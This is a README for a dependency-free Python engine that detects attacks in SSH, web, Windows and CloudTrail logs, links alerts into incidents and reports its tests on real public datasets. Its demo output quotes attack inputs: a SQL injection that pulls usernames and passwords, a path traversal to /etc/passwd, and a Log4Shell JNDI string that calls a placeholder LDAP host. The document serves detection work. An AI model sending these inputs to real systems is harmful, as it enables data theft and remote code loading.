# log-detection-engine

[![tests](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/tests.yml/badge.svg)](https://github.com/rrahulvenkat/log-detection-engine/actions/workflows/tests.yml)

A small detection engine in plain Python 3.10+ (no dependencies). It reads
SSH, web server, Windows and AWS CloudTrail logs, turns every line into
one shared event format, runs independent detection rules over all of
them together, and links the alerts into incidents labelled with MITRE
ATT&CK techniques.

```
log files ──> parsers ──> LogEvents ──> rules ──> alerts ──> correlation ──> incidents
              (format     (one shared   (each rule            (by shared user/IP,
               detected)   format)       is a class)            time gaps, sequences)
```

## What it looks like

A made-up attack on a web shop behind a load balancer (the demo in
[web.py](detection_engine/web.py)): a scanner, SQL injection and path
traversal that got answers, a Log4Shell probe, and WordPress password
guessing that ends in a login. 52 requests become 10 alerts and 3
incidents:

```
$ log-detection-engine access.log --trust-proxy 10.0.0.2
access.log: web-access, 52 lines, 52 events, 0 unreadable

10 alerts -> 3 incidents

[CRITICAL] score 100 | 2026-11-27 14:05-14:05 | ip:198.51.100.99
  story:      Credential Access
  techniques: T1110
    14:05:20 high     5 failed logins from 198.51.100.99 in 20s
    14:05:45 critical 198.51.100.99 logged in after a brute-force attempt

[HIGH] score 94 | 2026-11-27 14:01-14:02 | ip:203.0.113.66
  story:      Reconnaissance -> Initial Access
  techniques: T1190, T1595.002, T1595.003
  sequence:   web recon then attack
    14:01:00 low      203.0.113.66 is using nikto (Mozilla/5.00 (Nikto/2.5.0) (Evasions:None) (Test:0)
    14:01:09 low      sensitive-file from 203.0.113.66: GET /config.php.bak -> 404 (refused)
    14:01:19 medium   203.0.113.66 asked for 20 missing paths in 19s (e.g. /.env, /.git/HEAD, /admin)
    14:02:00 medium   sql-injection from 203.0.113.66: GET /products?id=3 UNION SELECT username,password FROM users-- -> 500 (server error: the input reached something)
    14:02:05 high     sql-injection from 203.0.113.66: GET /products?id=3 UNION SELECT username,password FROM users-- -> 200 (answered normally: check whether it worked, encoded 2x)
    14:02:20 high     path-traversal from 203.0.113.66: GET /download?file=../../etc/passwd -> 200 (answered normally: check whether it worked, encoded 2x)
    14:02:20 high     sensitive-file from 203.0.113.66: GET /download?file=../../etc/passwd -> 200 (answered normally: check whether it worked, encoded 2x)

[MEDIUM] score 25 | 2026-11-27 14:02-14:02 | ip:198.51.100.77
  story:      Initial Access
  techniques: T1190
    14:02:30 medium   log4shell from 198.51.100.77: GET / with user agent ${jndi:ldap://203.0.113.200:1389/Exploit} -> 200 (in a header: the status can't tell if it worked)
```

The scanner's seven alerts become one incident, told as a story
(reconnaissance, then initial access) that matches a known sequence. The
password guesser is CRITICAL because it got in. Without
`--trust-proxy`, the guessing and the customers' logins would all be
blamed on the load balancer.

## On real logs

Made-up demos only show that the rules do what I meant. So the engine was
also run on three public datasets of real logs
([eval/real_data.py](eval/real_data.py) downloads them into the git-ignored
`data/` folder; full report with IPs masked:
[results/REAL_DATA.md](results/REAL_DATA.md)):

| Dataset | What it is | Answer key? |
|---|---|---|
| [Loghub OpenSSH](https://github.com/logpai/loghub/tree/master/OpenSSH) | 2,000 lines from a real SSH server under attack | **yes**: Loghub labels every line's message type |
| [Elastic apache_logs](https://github.com/elastic/examples/tree/master/Common%20Data%20Formats/apache_logs) | 10,000 access-log lines from a real website, May 2015 | no: alerts reviewed by hand |
| [SecRepo](http://www.secrepo.com/self.logs/) access logs | another real website, 1-7 March 2017 (8,044 lines) | no: **held out**, chosen before looking and run once, after the fixes |

**The first run found six real problems:**

| | first run | after the fixes |
|---|---|---|
| SSH attempts counted (answer key: 532) | 521 | **532** |
| SSH brute-force IPs found (answer key: 11) | 9 | **11**, no false alarms |
| SSH incidents | **1**: all 9 attackers merged | 11, one per attacker, each HIGH |
| Elastic: false alarms | 2 of 2 alerts | **0** |
| Elastic: WordPress and admin-panel probing by 34 IPs over 4 days | missed | caught (one WordPress alert) |

1. **`message repeated 5 times: [ Failed password ... ]` counted as 1
   attempt.** It hid both missed SSH attackers. The SSH tools in my
   [ssh-detection-eval](https://github.com/rrahulvenkat/ssh-detection-eval)
   series had found and fixed this, but the fix never reached the lesson
   code this engine was copied from.
2. **A username starting with a space** (`invalid user  0101`) wasn't read.
   Usernames are now matched greedily and the IP taken from the last
   `from <ip> port <n>`, which also stops a fake IP in the username from
   framing someone else.
3. **Correlation merged strangers.** The 9 attackers all guessed `root` and
   `admin`, and correlation linked alerts that share a user, so 9 unrelated
   attackers became one incident. A failed login's username is the
   attacker's guess, not who they are, so failed logins now link by IP
   only.
4. **An incident could be rated below its own alert.** One HIGH brute-force
   alert scored as a MEDIUM incident, so a server with 11 attackers exited
   with "nothing serious". An incident is now never below its worst alert.
5. **Both web alerts were false positives:** browser user agents such as
   `Opera Mini/2.1; U; id)`, where `id` is the language code for
   Indonesian, matched the command-injection pattern. Command injection is
   no longer looked for in user agents (Shellshock still is).
6. **Botnet-style probing slipped past every per-IP rule.** Dozens of IPs
   each asked for `/wp-login.php` or `/administrator/` once or twice. A new
   rule counts *different IPs* getting 404s for software the site doesn't
   run.

**The held-out week** (run after the fixes): 2 alerts, both real. 173 IPs
probed for WordPress over the week, and one IP enumerated log-archive file
names (20 misses in 29 seconds; probably a download script on a site that
publishes datasets, so real behaviour but not an attack). The review also
found what the engine **missed**: a probe for SQL errors made only of
quotes, a few WordPress plugin and PrestaShop exploit paths, each a single
request answered with 404. And the probing alert fires once at 5 IPs, so it
reports "5 different IPs" for a campaign that reached 173.

**Read this with care:** fixes 1-6 were made after seeing the SSH and
Elastic data, so their scores there aren't independent. That's why the
SecRepo week was held out. CloudTrail hasn't been tested on real data yet.

### Windows: EVTX-ATTACK-SAMPLES

[EVTX-ATTACK-SAMPLES](https://github.com/sbousseaden/EVTX-ATTACK-SAMPLES) is
a public collection of 278 Windows event logs, each recorded while one
attack technique was carried out. The engine reads them through its new
`.evtx` converter ([eval/windows_samples.py](eval/windows_samples.py);
report: [results/WINDOWS_SAMPLES.md](results/WINDOWS_SAMPLES.md)). The files
are GPL-3.0, so they're downloaded into `data/` and never committed.

All 278 files converted (37,364 records, none damaged). Most are Sysmon or
PowerShell logs that this engine doesn't read; 38 files hold events it does.

**The answer key**, written from the file names before the first run: the
6 samples whose technique the engine claims to detect.

| Sample | Rule | first run | after the fixes |
|---|---|---|---|
| Security log cleared (1102) | log-cleared | caught | caught |
| System log cleared (104) | log-cleared | **missed** | caught |
| Guest added to Administrators (4732) | new-admin | caught | caught |
| Fake computer account created (4720) | new-admin | caught | caught |
| Remote service running plain `cmd.exe` (7045) | suspicious-service | **missed** | caught |
| Service running `%COMSPEC% /c ...` into a named pipe (7045) | suspicious-service | caught | caught |

The real data found **four problems**:

7. **The engine crashed.** Windows console and service logons have no IP,
   and the new-IP rule put `None` into its list of a user's IPs, then
   failed while printing it. Logins without an IP are now skipped by that
   rule.
8. **Only the Security log's clearing was known.** Event 104 means another
   log was cleared (the System log here). It's now read, but only from the
   Event Log service: event IDs are only unique per provider, and Remote
   Desktop uses 104 for something else.
9. **A service that was just `cmd.exe` passed.** The rule wanted `cmd.exe /c`.
   A shell or script host anywhere in a service's path now counts, and so
   does a path with no folder at all (`calc.exe`): real services are
   registered with a full path.
10. **"IEUser added None to Administrators".** When a local account or a
    built-in identity joins a group, Windows names the member only by its
    SID. The alert now falls back to the SID and names the well-known ones:
    here, the built-in Guest account and NETWORK SERVICE, as the sample's
    name says.

**Every other alert** (24 files) was the same real event: the log being
cleared, apparently by whoever recorded each sample, before starting. They
are true detections of a real clearing, not of the technique the file is
named after. So on these files the engine raised **no false alarms**, but
a log that is routinely cleared before testing teaches little about noise.
The second run's 6 of 6 isn't independent either: two rules were fixed
after the first run missed those files.

## What it detects

| Log | Parser | Detections |
|---|---|---|
| SSH (syslog `auth.log`) | `SyslogSSHParser` | brute force, login after brute force, login from a new IP |
| Web access logs (Apache/Nginx "combined") | `WebAccessParser` | SQL injection, path traversal, XSS, command injection, Log4Shell, Shellshock, sensitive files (rated by the response status), scanner tools, wordlist scanning, probing spread across many IPs, login-form brute force |
| Windows event logs (`.evtx`, or `wevtutil` XML) | `WindowsEventParser` | RDP brute force, cleared logs (Security and others), new admins, suspicious services, encoded PowerShell |
| AWS CloudTrail (JSON lines) | `CloudTrailParser` | console login without MFA, sensitive actions (new keys, policies, logging turned off) |
| any | | unusual login volume and unusual hours, against each user's own baseline |

The rules don't care where an event came from: the same `BruteForceRule`
catches SSH, RDP, cloud console and website password guessing.

## Running it

```bash
pip install -e .                                        # from this folder
pip install -e ".[evtx]"                                # also read Windows .evtx files
log-detection-engine access.log --trust-proxy 10.0.0.2  # or: python -m detection_engine ...
log-detection-engine auth.log security.xml --year 2026 --alerts
log-detection-engine Security.evtx                      # .evtx is converted on the fly
python -m detection_engine.evtx Security.evtx > s.xml   # or convert it to XML lines
python -m detection_engine.web                      # the web demo: an attack on a shop
python -m detection_engine.windows                  # the Windows demo: an RDP intrusion
pytest                                              # or: python tests/test_engine.py
python eval/real_data.py --download                 # the real-data evaluations
python eval/windows_samples.py --download           # (needs the [evtx] extra)
```

Each file's format is detected on its own, then events from every file go
through the rules together, so one attacker seen in two logs becomes one
incident. Exit codes: `0` nothing HIGH or above, `1` a HIGH or CRITICAL
incident, `2` an error.

`--trust-proxy` names your load balancers. Without it, `X-Forwarded-For`
is ignored, because from the internet it's a header anyone can type.

## Layout

| Module | What's in it |
|---|---|
| `events.py` | `LogEvent`, the shared format |
| `parsers.py` | `LogParser` (the shared parsing steps), SSH and CloudTrail parsers, `detect_parser()` |
| `rules.py` | `Rule`, `Alert`, `Severity`, `Timeline`, `DetectionEngine`, the core rules |
| `stats.py` | robust z-scores (median and MAD) for baselines |
| `baselines.py` | rules that learn what's normal per user |
| `evtx.py` | Windows `.evtx` files to one-event-per-line XML (optional `python-evtx`) |
| `correlation.py` | linking alerts (union-find), splitting by time gaps, risk scores, ATT&CK labels, sequences |
| `windows.py`, `web.py` | a parser and rules for each, with a demo and tests |
| `__main__.py` | the command line |

## Where it came from

I built this while learning Python, and the design is taught step by step
in my [python_learning_journey](https://github.com/rrahulvenkat/python_learning_journey)
lessons: [oop/](https://github.com/rrahulvenkat/python_learning_journey/tree/main/oop) (classes, inheritance, polymorphism) and
[statistics_and_baselines.py](https://github.com/rrahulvenkat/python_learning_journey/tree/main/fundamentals/statistics_and_baselines.py).
`events.py`, `parsers.py`, `rules.py` and `stats.py` started as **copies**
of the parts the engine needs, so the engine runs on its own and editing
a lesson can't break it. The copies are the engine's now: fix bugs here,
and expect the lessons and the engine to differ over time.

## Limits

- Every file is read into memory; it isn't built for gigabytes of logs.
- Real logs belong in `data/`, which is git-ignored (so is `*.log`).
- Access logs don't record POST bodies or most headers, so attacks sent
  there are invisible (see section 8 of `web.py`).
- Signatures catch the bulk of automated attacks, not a patient attacker.
- The demos use made-up logs (documentation and private IP ranges only).
  Real data has been tested for SSH, web and Windows logs (above); only
  the SSH data has a full answer key, and CloudTrail hasn't been tested.
